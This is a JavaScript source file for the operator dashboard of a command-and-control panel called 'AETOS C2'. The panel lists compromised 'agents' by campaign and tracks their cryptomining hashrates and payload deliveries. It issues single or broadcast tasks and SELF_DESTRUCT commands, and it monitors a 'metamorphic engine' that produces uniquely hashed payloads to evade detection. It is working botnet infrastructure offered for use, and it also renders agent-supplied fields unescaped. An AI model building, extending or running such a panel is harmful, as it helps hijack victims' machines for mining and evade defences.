/**
 * AETOS C2 — Operator Dashboard Application Logic
 * ──────────────────────────────────────────────────
 * Handles authentication, API communication, real-time WebSocket
 * updates, and dashboard state management.
 */

(function () {
    'use strict';

    // ─── State ─────────────────────────────────────────────────────────────────

    const state = {
        token: null,
        ws: null,
        agents: [],
        events: [],
        currentView: 'overview',
        refreshInterval: null,
    };

    // ─── API Client ────────────────────────────────────────────────────────────

    const api = {
        baseUrl: window.location.origin,

        async request(method, path, body = null) {
            const headers = { 'Content-Type': 'application/json' };
            if (state.token) {
                headers['Authorization'] = `Bearer ${state.token}`;
            }

            const opts = { method, headers };
            if (body) opts.body = JSON.stringify(body);

            const resp = await fetch(`${this.baseUrl}${path}`, opts);
            if (resp.status === 401) {
                logout();
                throw new Error('Session expired');
            }
            return resp.json();
        },

        login: (user, pass) => api.request('POST', '/api/operator/login', { username: user, password: pass }),
        getAgents: () => api.request('GET', '/api/operator/agents'),
        getAgent: (id) => api.request('GET', `/api/operator/agents/${id}`),
        getDashboard: () => api.request('GET', '/api/operator/dashboard'),
        createTask: (data) => api.request('POST', '/api/operator/task', data),
        broadcastTask: (data) => api.request('POST', '/api/operator/broadcast', data),
        getMetamorphicStatus: () => api.request('GET', '/api/operator/metamorphic/status'),
        getModules: () => api.request('GET', '/api/operator/metamorphic/modules'),
    };

    // ─── DOM Helpers ───────────────────────────────────────────────────────────

    const $ = (sel) => document.querySelector(sel);
    const $$ = (sel) => document.querySelectorAll(sel);
    const show = (el) => { if (typeof el === 'string') el = $(el); el.hidden = false; };
    const hide = (el) => { if (typeof el === 'string') el = $(el); el.hidden = true; };

    function timeAgo(dateStr) {
        if (!dateStr) return 'Never';
        const diff = (Date.now() - new Date(dateStr).getTime()) / 1000;
        if (diff < 60) return `${Math.floor(diff)}s ago`;
        if (diff < 3600) return `${Math.floor(diff / 60)}m ago`;
        if (diff < 86400) return `${Math.floor(diff / 3600)}h ago`;
        return `${Math.floor(diff / 86400)}d ago`;
    }

    function formatHashrate(h) {
        if (!h || h === 0) return '—';
        if (h >= 1e6) return `${(h / 1e6).toFixed(2)} MH/s`;
        if (h >= 1e3) return `${(h / 1e3).toFixed(2)} KH/s`;
        return `${h.toFixed(1)} H/s`;
    }

    function statusBadge(status) {
        const cls = `badge badge-${status}`;
        return `<span class="${cls}">${status}</span>`;
    }

    function now() {
        return new Date().toLocaleTimeString('en-US', { hour12: false });
    }

    // ─── Authentication ────────────────────────────────────────────────────────

    function initLogin() {
        $('#login-form').addEventListener('submit', async (e) => {
            e.preventDefault();
            hide('#login-error');

            const user = $('#login-username').value.trim();
            const pass = $('#login-password').value;

            try {
                const data = await api.login(user, pass);
                state.token = data.token;
                localStorage.setItem('aetos_token', data.token);
                showDashboard();
            } catch (err) {
                show('#login-error');
                $('#login-error').textContent = 'Authentication failed';
            }
        });

        // Check for existing token
        const savedToken = localStorage.getItem('aetos_token');
        if (savedToken) {
            state.token = savedToken;
            showDashboard();
        }
    }

    function logout() {
        state.token = null;
        localStorage.removeItem('aetos_token');
        if (state.ws) state.ws.close();
        if (state.refreshInterval) clearInterval(state.refreshInterval);

        $('#login-screen').classList.add('active');
        $('#dashboard-screen').classList.remove('active');
    }

    // ─── Dashboard ─────────────────────────────────────────────────────────────

    function showDashboard() {
        $('#login-screen').classList.remove('active');
        $('#dashboard-screen').classList.add('active');

        connectWebSocket();
        refreshAll();

        // Auto-refresh every 30 seconds
        state.refreshInterval = setInterval(refreshAll, 30000);

        // Update clock
        setInterval(() => {
            $('#current-time').textContent = new Date().toLocaleString('en-US', {
                hour12: false, hour: '2-digit', minute: '2-digit', second: '2-digit'
            });
        }, 1000);
    }

    async function refreshAll() {
        try {
            await Promise.all([
                refreshDashboardStats(),
                refreshAgents(),
            ]);
        } catch (err) {
            console.error('Refresh error:', err);
        }
    }

    async function refreshDashboardStats() {
        try {
            const data = await api.getDashboard();

            // Agent stats
            const agents = data.agents || {};
            const total = Object.values(agents).reduce((a, b) => a + b, 0);
            $('#stat-total-agents .stat-value').textContent = total;
            $('#stat-active-agents .stat-value').textContent = agents.active || 0;
            $('#stat-mining-agents .stat-value').textContent = agents.mining || 0;
            $('#stat-dead-agents .stat-value').textContent = agents.dead || 0;
            $('#stat-hashrate .stat-value').textContent = formatHashrate(data.total_hashrate);
            $('#stat-sessions .stat-value').textContent = data.active_sessions || 0;

            // Task summary
            const taskSummary = data.tasks || {};
            const summaryEl = $('#task-summary');
            summaryEl.innerHTML = Object.entries(taskSummary).map(([status, count]) =>
                `<div class="task-summary-item">
                    <span class="label">${status}</span>
                    <span class="value">${count}</span>
                </div>`
            ).join('');

            // Metamorphic stats
            const meta = data.metamorphic || {};
            if ($('#stat-meta-generated')) {
                $('#stat-meta-generated .stat-value').textContent = meta.total_generated || 0;
            }
            if ($('#stat-meta-unique')) {
                $('#stat-meta-unique .stat-value').textContent = meta.unique_hashes || 0;
            }
            if ($('#stat-meta-rate')) {
                $('#stat-meta-rate .stat-value').textContent =
                    `${(meta.uniqueness_rate || 0).toFixed(1)}%`;
            }
        } catch (err) {
            console.error('Dashboard stats error:', err);
        }
    }

    async function refreshAgents() {
        try {
            state.agents = await api.getAgents();
            renderAgentTable();
            updateAgentSelect();
        } catch (err) {
            console.error('Agent refresh error:', err);
        }
    }

    function renderAgentTable() {
        const tbody = $('#agents-tbody');
        const filter = $('#agent-filter-status').value;
        const search = ($('#agent-search').value || '').toLowerCase();

        let agents = state.agents;
        if (filter) agents = agents.filter(a => a.status === filter);
        if (search) agents = agents.filter(a =>
            a.id.toLowerCase().includes(search) ||
            (a.hostname || '').toLowerCase().includes(search) ||
            (a.campaign || '').toLowerCase().includes(search)
        );

        tbody.innerHTML = agents.map(a => `
            <tr>
                <td title="${a.id}">${a.id.substring(0, 12)}...</td>
                <td>${statusBadge(a.status)}</td>
                <td>${a.campaign || '—'}</td>
                <td>${a.os || 'linux'} / ${a.arch || 'x64'}</td>
                <td title="${a.last_seen || ''}">${timeAgo(a.last_seen)}</td>
                <td>${a.check_ins || 0}</td>
                <td>${formatHashrate(a.hashrate)}</td>
                <td>
                    <button class="btn btn-small btn-ghost" onclick="window._taskAgent('${a.id}')">Task</button>
                    <button class="btn btn-small btn-danger" onclick="window._destroyAgent('${a.id}')">Kill</button>
                </td>
            </tr>
        `).join('');
    }

    function updateAgentSelect() {
        const select = $('#task-agent');
        const current = select.value;
        select.innerHTML = '<option value="">Select agent...</option>';
        state.agents.forEach(a => {
            const opt = document.createElement('option');
            opt.value = a.id;
            opt.textContent = `${a.id.substring(0, 12)}... (${a.status})`;
            select.appendChild(opt);
        });
        if (current) select.value = current;
    }

    // ─── WebSocket ─────────────────────────────────────────────────────────────

    function connectWebSocket() {
        const protocol = location.protocol === 'https:' ? 'wss:' : 'ws:';
        const url = `${protocol}//${location.host}/ws/dashboard?token=${state.token}`;

        state.ws = new WebSocket(url);

        state.ws.onopen = () => {
            $('#ws-status').className = 'status-dot connected';
            $('#ws-status-text').textContent = 'Connected';
            addEvent('WebSocket connected', 'success');
        };

        state.ws.onclose = () => {
            $('#ws-status').className = 'status-dot disconnected';
            $('#ws-status-text').textContent = 'Disconnected';
            // Reconnect after 5 seconds
            setTimeout(connectWebSocket, 5000);
        };

        state.ws.onerror = () => {
            $('#ws-status').className = 'status-dot disconnected';
        };

        state.ws.onmessage = (evt) => {
            try {
                const data = JSON.parse(evt.data);
                handleWsEvent(data);
            } catch (err) {
                console.error('WS parse error:', err);
            }
        };
    }

    function handleWsEvent(data) {
        const eventType = data.event || 'unknown';

        switch (eventType) {
            case 'agent_auth':
                addEvent(`Agent ${data.agent_id?.substring(0, 12)}... authenticated`, 'success');
                refreshAgents();
                break;
            case 'agent_active':
                addEvent(`Agent ${data.agent_id?.substring(0, 12)}... key exchange complete`, 'success');
                refreshAgents();
                break;
            case 'payload_delivered':
                addEvent(
                    `Payload delivered to ${data.agent_id?.substring(0, 12)}... ` +
                    `[${data.hash}... ${data.size} bytes]`, 'info'
                );
                break;
            case 'agent_checkin':
                addEvent(
                    `Check-in: ${data.agent_id?.substring(0, 12)}... ` +
                    `${data.hashrate ? formatHashrate(data.hashrate) : ''} ` +
                    `(${data.pending_tasks} pending tasks)`, 'info'
                );
                refreshDashboardStats();
                break;
            case 'task_created':
                addEvent(
                    `Task ${data.type} issued for ${data.agent_id?.substring(0, 12)}...`, 'warning'
                );
                break;
            default:
                addEvent(`Event: ${JSON.stringify(data)}`, 'info');
        }
    }

    // ─── Event Feed ────────────────────────────────────────────────────────────

    function addEvent(message, type = 'info') {
        const time = now();
        const event = { time, message, type };
        state.events.unshift(event);
        if (state.events.length > 200) state.events.pop();

        // Update overview event feed
        const feed = $('#event-feed');
        const li = document.createElement('li');
        li.className = `event-item event-${type}`;
        li.innerHTML = `<span class="event-time">${time}</span>${message}`;
        feed.prepend(li);
        while (feed.children.length > 50) feed.lastChild.remove();

        // Update log view
        const logFeed = $('#log-feed');
        const entry = document.createElement('div');
        entry.className = 'log-entry';
        entry.innerHTML = `<span class="log-time">${time}</span><span class="log-event">[${type.toUpperCase()}]</span>${message}`;
        logFeed.prepend(entry);
        while (logFeed.children.length > 500) logFeed.lastChild.remove();
    }

    // ─── Navigation ────────────────────────────────────────────────────────────

    function initNavigation() {
        $$('.nav-item').forEach(item => {
            item.addEventListener('click', () => {
                const view = item.dataset.view;
                switchView(view);
            });
        });
    }

    function switchView(viewName) {
        state.currentView = viewName;

        $$('.nav-item').forEach(n => n.classList.remove('active'));
        $(`.nav-item[data-view="${viewName}"]`).classList.add('active');

        $$('.view').forEach(v => v.classList.remove('active'));
        $(`#view-${viewName}`).classList.add('active');

        $('#view-title').textContent = {
            overview: 'Overview',
            agents: 'Agent Management',
            tasks: 'Task Control',
            metamorphic: 'Metamorphic Engine',
            logs: 'Event Log',
        }[viewName] || viewName;

        // Load view-specific data
        if (viewName === 'metamorphic') loadMetamorphicView();
    }

    async function loadMetamorphicView() {
        try {
            const modules = await api.getModules();
            const container = $('#modules-list');
            if (modules.length === 0) {
                container.innerHTML = '<p class="muted">No modules found in modules directory.</p>';
            } else {
                container.innerHTML = modules.map(m =>
                    `<div class="module-card">
                        <h4>${m.name}</h4>
                        <div class="meta">
                            Type: ${m.type} · Files: ${m.files} · Size: ${(m.total_size / 1024).toFixed(1)} KB
                        </div>
                    </div>`
                ).join('');
            }
        } catch (err) {
            console.error('Module load error:', err);
        }
    }

    // ─── Task Management ───────────────────────────────────────────────────────

    function initTasking() {
        // Single task form
        $('#task-form').addEventListener('submit', async (e) => {
            e.preventDefault();
            const agentId = $('#task-agent').value;
            const taskType = $('#task-type').value;
            let params = {};

            try {
                const paramStr = $('#task-params').value.trim();
                if (paramStr) params = JSON.parse(paramStr);
            } catch (err) {
                alert('Invalid JSON parameters');
                return;
            }

            try {
                const result = await api.createTask({
                    agent_id: agentId,
                    task_type: taskType,
                    parameters: params,
                });
                addEvent(`Task created: ${result.task_id}`, 'success');
                $('#task-params').value = '';
            } catch (err) {
                addEvent(`Task creation failed: ${err.message}`, 'danger');
            }
        });

        // Broadcast modal
        $('#broadcast-btn').addEventListener('click', () => show('#broadcast-modal'));
        $('#broadcast-cancel').addEventListener('click', () => hide('#broadcast-modal'));
        $('.modal-overlay').addEventListener('click', () => hide('#broadcast-modal'));

        $('#broadcast-form').addEventListener('submit', async (e) => {
            e.preventDefault();
            const taskType = $('#broadcast-type').value;
            let params = {};

            try {
                const paramStr = $('#broadcast-params').value.trim();
                if (paramStr) params = JSON.parse(paramStr);
            } catch (err) {
                alert('Invalid JSON parameters');
                return;
            }

            try {
                const result = await api.broadcastTask({
                    task_type: taskType,
                    parameters: params,
                });
                addEvent(`Broadcast: ${taskType} sent to ${result.count} agents`, 'warning');
                hide('#broadcast-modal');
            } catch (err) {
                addEvent(`Broadcast failed: ${err.message}`, 'danger');
            }
        });
    }

    // ─── Global Actions ────────────────────────────────────────────────────────

    window._taskAgent = (agentId) => {
        switchView('tasks');
        $('#task-agent').value = agentId;
    };

    window._destroyAgent = async (agentId) => {
        if (!confirm(`Send SELF_DESTRUCT to agent ${agentId.substring(0, 12)}...?`)) return;
        try {
            await api.createTask({
                agent_id: agentId,
                task_type: 'SELF_DESTRUCT',
                parameters: {},
            });
            addEvent(`SELF_DESTRUCT sent to ${agentId.substring(0, 12)}...`, 'danger');
        } catch (err) {
            addEvent(`Failed to destroy agent: ${err.message}`, 'danger');
        }
    };

    // ─── Misc Init ─────────────────────────────────────────────────────────────

    function initMisc() {
        $('#logout-btn').addEventListener('click', logout);
        $('#refresh-btn').addEventListener('click', refreshAll);
        $('#clear-logs-btn').addEventListener('click', () => {
            $('#log-feed').innerHTML = '';
            state.events = [];
        });

        // Agent table filters
        $('#agent-filter-status').addEventListener('change', renderAgentTable);
        $('#agent-search').addEventListener('input', renderAgentTable);
    }

    // ─── Boot ──────────────────────────────────────────────────────────────────

    document.addEventListener('DOMContentLoaded', () => {
        initLogin();
        initNavigation();
        initTasking();
        initMisc();
    });

})();
